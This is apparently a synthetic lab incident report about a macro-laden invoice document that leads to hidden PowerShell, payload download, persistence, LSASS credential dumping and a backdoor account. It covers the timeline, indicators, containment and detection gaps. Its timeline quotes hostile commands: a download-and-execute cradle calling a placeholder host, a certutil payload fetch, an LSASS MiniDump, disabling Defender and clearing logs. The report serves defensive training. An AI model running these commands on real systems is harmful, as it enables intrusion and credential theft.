# Incident Report: IR-2026-001 Malicious invoice macro leads to credential dumping

> **EXAMPLE.** This report is built from the synthetic lab scenario
> [`samples/scenarios/scenario01_invoice_macro_intrusion.jsonl`](../../samples/scenarios/scenario01_invoice_macro_intrusion.jsonl).
> All hosts, users, domains (`.example`) and IPs (RFC 5737) are fictional.

| Field | Value |
|---|---|
| Report ID | IR-2026-001 |
| Severity | **Critical** (credential dumping and defence tampering on an endpoint) |
| Status | Contained (lab exercise) |
| Detected | 2026-12-05 18:41 UTC by Wazuh rule 100100 (encoded PowerShell) |
| Analyst | Gurmandeep Johal |
| Affected assets | WIN11-LAB01.lab.example; accounts LAB\jdoe, LAB\labadmin; new local account svc_backup |
| ATT&CK techniques | T1059.001, T1105, T1547.001, T1033, T1053.005, T1685, T1003.001, T1136.001, T1685.005 |
| Related tickets | TRI-2026-0412 (initial alert) |

## 1. Executive summary

On 5 December 2026 a user on WIN11-LAB01 opened a macro-enabled "invoice" document from their Downloads folder.
The macro started hidden PowerShell that downloaded a program, set it to start automatically, and within 25 minutes
was running with administrator rights. It then turned off antivirus protection, copied the memory of the Windows
credential process (LSASS), created a backdoor account and cleared a system log. The host has been isolated and
the accounts reset. Any password used on that machine should be treated as stolen.

## 2. Detection

The first alert was Wazuh rule **100100** (PowerShell with an encoded command, level 10) at 18:41:19 UTC. Tier 1
triage (TRI-2026-0412) found `WINWORD.EXE` as the parent process, which is never normal, and escalated within
15 minutes. Nine custom rules fired in total; the critical LSASS alert (100110) came 22 minutes after the first.

## 3. Timeline (UTC, 2026-12-05)

| Time | Account | Event | Evidence | ATT&CK |
|---|---|---|---|---|
| 18:41:03 | LAB\jdoe | Word opens `Downloads\Invoice_88231.docm` | Sysmon 1 | (T1566.001, initial access, assumed: email not in scope) |
| 18:41:19 | LAB\jdoe | Word spawns `powershell.exe -nop -w hidden -enc ...`; decodes to `IEX (New-Object Net.WebClient).DownloadString('hxxps://cdn.files[.]example/s.ps1')` | Wazuh 100100, Sigma `win_proc_powershell_encoded_command` | T1059.001 |
| 18:41:20 | LAB\jdoe | PowerShell connects to `cdn.files[.]example` (203.0.113[.]77:443) | Sysmon 3 | T1071.001 |
| 18:41:24 | LAB\jdoe | `certutil -urlcache -split -f hxxps://cdn.files[.]example/odupdate.exe` into `AppData\Roaming\OneDriveUpdate\` | Wazuh 100140 | T1105 |
| 18:41:27 | LAB\jdoe | Run key `OneDriveUpdate` -> `odupdate.exe` (masquerading as OneDrive) | Wazuh 100130 | T1547.001 |
| 18:41:30 | LAB\jdoe | `odupdate.exe` starts, connects to `update-check[.]example` (198.51.100[.]66:8443) | Sysmon 1, Sysmon 3 (**no alert**) | T1071.001 |
| 18:42:02 | LAB\jdoe | `whoami /all` | Wazuh 100150 (level 3) | T1033 |
| 18:42:40 | LAB\jdoe | Scheduled task `OneDriveUpdateCheck` every 30 min | Wazuh 100120 | T1053.005 |
| 19:03:11 | LAB\labadmin | `Set-MpPreference -DisableRealtimeMonitoring $true` (parent `odupdate.exe`) | Wazuh 100170 | T1685 |
| 19:03:40 | LAB\labadmin | `rundll32 comsvcs.dll, MiniDump 812 C:\ProgramData\dbg\l.dmp full`; rundll32 opens lsass.exe with 0x1FFFFF | Wazuh 100110, 100111 | T1003.001 |
| 19:04:30 | LAB\labadmin | `net user svc_backup ... /add`; Security 4720 | Wazuh 100160, built-in 60109 | T1136.001 |
| 19:06:02 | LAB\labadmin | `wevtutil cl System` | Wazuh 100180 | T1685.005 |

Detection rows generated with `soclab hunt samples/scenarios/scenario01_invoice_macro_intrusion.jsonl -f md`.

## 4. Scope and impact

- **Host:** WIN11-LAB01 only. No other agent showed these IOCs or rules in the same window.
- **Accounts:** LAB\jdoe (initial user), LAB\labadmin (used from 19:03; LSASS dump means its hash and any cached
  credentials on the host are exposed), new local account `svc_backup`.
- **Data:** an LSASS dump was written to `C:\ProgramData\dbg\l.dmp`. No exfiltration was observed in the logs
  collected, but outbound traffic from `odupdate.exe` was not inspected (Sysmon 3 shows connections, not content).

## 5. Indicators of compromise (defanged)

| Type | Value | Context |
|---|---|---|
| Domain | `cdn.files[.]example` | Stage-1 script and payload download |
| Domain | `update-check[.]example` | C2 from `odupdate.exe` |
| IP | `203.0.113[.]77` | Resolves from `cdn.files[.]example` |
| IP | `198.51.100[.]66` (TCP 8443) | C2 |
| File | `%APPDATA%\OneDriveUpdate\odupdate.exe` | Payload (hash in Sysmon 1 event) |
| File | `Downloads\Invoice_88231.docm` | Lure document |
| File | `C:\ProgramData\dbg\l.dmp` | LSASS dump |
| Registry | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveUpdate` | Persistence |
| Task | `\OneDriveUpdateCheck` | Persistence |
| Account | `svc_backup` (local) | Backdoor account |

## 6. Root cause

A macro-enabled Office document from the internet was allowed to run macros. Office did not block it (Mark of the
Web/macro policy not enforced on this host), and the user ran it. How the attacker obtained **labadmin** rights at
19:03 is **not visible** in the collected logs: no UAC bypass or exploitation events were captured. Most likely
labadmin credentials were cached or reused on this host; this is an open question for the follow-up.

## 7. Containment, eradication and recovery

| Action | Owner | Done |
|---|---|---|
| Isolate WIN11-LAB01 from the network (Wazuh active response / switch port) | SOC | [x] |
| Disable `svc_backup`; reset LAB\jdoe and LAB\labadmin; rotate any credential used on the host | IAM | [x] |
| Block `cdn.files[.]example`, `update-check[.]example`, 203.0.113[.]77, 198.51.100[.]66 at DNS and firewall | Network | [x] |
| Search all agents for the IOCs and rules 1001xx in the last 7 days | SOC | [x] |
| Collect `odupdate.exe` and the .docm for analysis; then reimage the host | IR | [ ] |

## 8. Detection gaps and lessons learned

1. **No alert for the C2 connection** from `odupdate.exe` (a new, unsigned binary in `AppData` making outbound
   connections on 8443). Add a rule for Sysmon 3 from user-writable paths to non-standard ports.
2. **No alert for Office spawning a shell.** The encoded-PowerShell rule caught it, but a plain `powershell.exe`
   child of `WINWORD.EXE` would have been missed. Add a parent-child rule (Office -> cmd/powershell/wscript).
3. **Privilege escalation not visible.** Enable 4624/4648 logon collection review for admin accounts and alert on
   admin logons to workstations.
4. `whoami /all` at level 3 was correctly low on its own, but in correlation with 100100 on the same host within
   5 minutes it should raise severity. Candidate for a Wazuh frequency/correlation rule.

## 9. Recommendations

1. Block macros in files from the internet via Group Policy / Intune (High, Endpoint team).
2. Enable Defender **Tamper Protection** so `Set-MpPreference` cannot turn protection off (High, Endpoint team).
3. Enable **LSA protection (RunAsPPL)** and Credential Guard to block LSASS dumping (High, Endpoint team).
4. Remove local admin rights from daily-use accounts; use LAPS for local admin passwords (Medium, IAM).
5. Ship the two new detections from section 8 and add them to `simulations.yml` (Medium, SOC).
